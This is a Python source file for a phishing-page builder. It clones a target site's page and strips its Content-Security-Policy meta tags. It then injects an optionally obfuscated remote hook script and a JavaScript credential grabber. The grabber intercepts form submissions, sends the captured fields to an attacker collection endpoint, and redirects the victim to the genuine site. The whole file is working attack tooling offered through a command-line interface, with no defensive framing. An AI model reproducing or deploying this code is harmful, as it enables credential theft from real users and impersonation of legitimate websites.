import asyncio
import json
import os
import re
import hashlib
import base64
from pathlib import Path
from urllib.parse import urljoin, urlparse

import httpx
from bs4 import BeautifulSoup


class PhishingBuilder:

    def __init__(self, timeout: int = 15):
        self.timeout = timeout
        self.headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.9",
        }

    async def clone_page(self, url: str) -> tuple[str, str]:
        async with httpx.AsyncClient(
            follow_redirects=True,
            timeout=self.timeout,
            headers=self.headers,
            verify=False,
        ) as client:
            resp = await client.get(url)
            resp.raise_for_status()
            html = resp.text
            final_url = str(resp.url)

        soup = BeautifulSoup(html, "html.parser")

        base_url = final_url
        base_tag = soup.find("base", href=True)
        if base_tag:
            href = base_tag["href"].strip()
            if href:
                base_url = urljoin(final_url, href)
            base_tag.decompose()

        for tag, attr in [
            ("img", "src"),
            ("link", "href"),
            ("script", "src"),
            ("source", "src"),
            ("video", "src"),
            ("audio", "src"),
            ("input", "src"),
        ]:
            for el in soup.find_all(tag, **{attr: True}):
                val = el[attr]
                if val and not val.startswith(("data:", "blob:", "javascript:", "#")):
                    el[attr] = urljoin(base_url, val)

        for el in soup.find_all(style=True):
            el["style"] = self._rewrite_css_urls(el["style"], base_url)

        for style_tag in soup.find_all("style"):
            if style_tag.string:
                style_tag.string = self._rewrite_css_urls(style_tag.string, base_url)

        for el in soup.find_all("a", href=True):
            href = el["href"]
            if href and not href.startswith(("javascript:", "#", "mailto:", "tel:")):
                el["href"] = urljoin(base_url, href)

        return str(soup), final_url

    def _rewrite_css_urls(self, css: str, base_url: str) -> str:
        def replace_url(match):
            url = match.group(1).strip("'\"")
            if url.startswith(("data:", "blob:")):
                return match.group(0)
            return f'url("{urljoin(base_url, url)}")'

        return re.sub(r'url\(([^)]+)\)', replace_url, css)

    def strip_csp(self, html: str) -> str:
        soup = BeautifulSoup(html, "html.parser")

        for meta in soup.find_all("meta"):
            equiv = meta.get("http-equiv", "").lower()
            if equiv in ("content-security-policy", "x-content-security-policy"):
                meta.decompose()

        return str(soup)

    def inject_cred_capture(self, html: str, collect_url: str, target_url: str) -> str:
        """Inject JS that intercepts form submissions and POSTs captured fields to the C2."""
        script = (
            "<script>(function(){"
            "var _cu=" + json.dumps(collect_url) + ";"
            "var _tu=" + json.dumps(target_url) + ";"
            "function _grab(f){"
            "var d={};"
            "try{var els=f.querySelectorAll('input,select,textarea');"
            "for(var i=0;i<els.length;i++){"
            "var e=els[i],n=e.name||e.id||e.type||('field'+i);"
            "if(e.type!=='hidden'&&e.type!=='submit'&&e.type!=='button')d[n]=e.value}"
            "}catch(x){}"
            "return d}"
            "document.addEventListener('submit',function(ev){"
            "var f=ev.target;"
            "if(!f||f.tagName!=='FORM')return;"
            "ev.preventDefault();ev.stopPropagation();"
            "var creds=_grab(f);"
            "creds._url=location.href;creds._ref=document.referrer;creds._ts=Date.now();"
            "try{navigator.sendBeacon(_cu,JSON.stringify(creds))}catch(x){"
            "var r=new XMLHttpRequest();r.open('POST',_cu);r.setRequestHeader('Content-Type','application/json');r.send(JSON.stringify(creds))}"
            "setTimeout(function(){location.href=_tu},800)"
            "},true)"
            "})()</script>"
        )
        if "</body>" in html.lower():
            idx = html.lower().rfind("</body>")
            html = html[:idx] + script + "\n" + html[idx:]
        elif "</html>" in html.lower():
            idx = html.lower().rfind("</html>")
            html = html[:idx] + script + "\n" + html[idx:]
        else:
            html += "\n" + script
        return html

    def inject_hook(self, html: str, hook_url: str, obfuscate: bool = False) -> str:
        if obfuscate:
            chars = ",".join(str(ord(c)) for c in hook_url)
            script = (
                f'<script>(function(){{var u=String.fromCharCode({chars});'
                f'var s=document.createElement(String.fromCharCode(115,99,114,105,112,116));'
                f's.src=u;document.body.appendChild(s)}})()</script>'
            )
        else:
            script = f'<script src="{hook_url}"></script>'

        if "</body>" in html.lower():
            idx = html.lower().rfind("</body>")
            html = html[:idx] + script + "\n" + html[idx:]
        elif "</html>" in html.lower():
            idx = html.lower().rfind("</html>")
            html = html[:idx] + script + "\n" + html[idx:]
        else:
            html += "\n" + script

        return html

    async def _download_asset(
        self, client: httpx.AsyncClient, url: str
    ) -> tuple[str, bytes | None, str]:
        try:
            resp = await client.get(url)
            resp.raise_for_status()
            content_type = resp.headers.get("content-type", "application/octet-stream")
            return url, resp.content, content_type
        except Exception:
            return url, None, ""

    async def inline_assets(self, html: str) -> str:
        soup = BeautifulSoup(html, "html.parser")
        urls = set()

        for link in soup.find_all("link", rel="stylesheet", href=True):
            urls.add(link["href"])
        for img in soup.find_all("img", src=True):
            if not img["src"].startswith("data:"):
                urls.add(img["src"])

        if not urls:
            return html

        async with httpx.AsyncClient(
            follow_redirects=True,
            timeout=self.timeout,
            headers=self.headers,
            verify=False,
        ) as client:
            tasks = [self._download_asset(client, u) for u in urls]
            results = await asyncio.gather(*tasks)

        asset_map = {}
        for url, content, ctype in results:
            if content is not None:
                asset_map[url] = (content, ctype)

        for link in soup.find_all("link", rel="stylesheet", href=True):
            href = link["href"]
            if href in asset_map:
                content, _ = asset_map[href]
                style_tag = soup.new_tag("style")
                style_tag.string = content.decode("utf-8", errors="replace")
                link.replace_with(style_tag)

        for img in soup.find_all("img", src=True):
            src = img["src"]
            if src in asset_map:
                content, ctype = asset_map[src]
                b64 = base64.b64encode(content).decode()
                mime = ctype.split(";")[0] if ctype else "image/png"
                img["src"] = f"data:{mime};base64,{b64}"

        return str(soup)

    async def build(
        self,
        target_url: str,
        hook_url: str,
        output_dir: str,
        options: dict | None = None,
    ) -> dict:
        options = options or {}
        do_inline = options.get("inline_assets", False)
        do_obfuscate = options.get("obfuscate_hook", False)
        custom_js = options.get("custom_js")
        filename = options.get("filename", "index.html")

        html, final_url = await self.clone_page(target_url)
        html = self.strip_csp(html)

        if do_inline:
            html = await self.inline_assets(html)

        html = self.inject_hook(html, hook_url, obfuscate=do_obfuscate)

        collect_url = hook_url.rsplit("/", 1)[0] + "/collect"
        html = self.inject_cred_capture(html, collect_url, target_url)

        if custom_js:
            html = html.replace("</body>", f"<script>{custom_js}</script>\n</body>")

        os.makedirs(output_dir, exist_ok=True)
        output_path = os.path.join(output_dir, filename)
        with open(output_path, "w", encoding="utf-8") as f:
            f.write(html)

        return {
            "output": output_path,
            "target": target_url,
            "final_url": final_url,
            "hook_url": hook_url,
            "size": len(html),
            "hash": hashlib.sha256(html.encode()).hexdigest()[:16],
            "options": options,
        }


async def main():
    import sys

    if len(sys.argv) < 3:
        print(f"Usage: {sys.argv[0]} <target_url> <hook_url> [output_dir]")
        sys.exit(1)

    target = sys.argv[1]
    hook = sys.argv[2]
    outdir = sys.argv[3] if len(sys.argv) > 3 else "./phish_output"

    builder = PhishingBuilder()
    result = await builder.build(target, hook, outdir)
    print(f"[+] Phishing page generated: {result['output']}")
    print(f"    Target: {result['target']}")
    print(f"    Size: {result['size']} bytes")
    print(f"    Hash: {result['hash']}")


if __name__ == "__main__":
    asyncio.run(main())
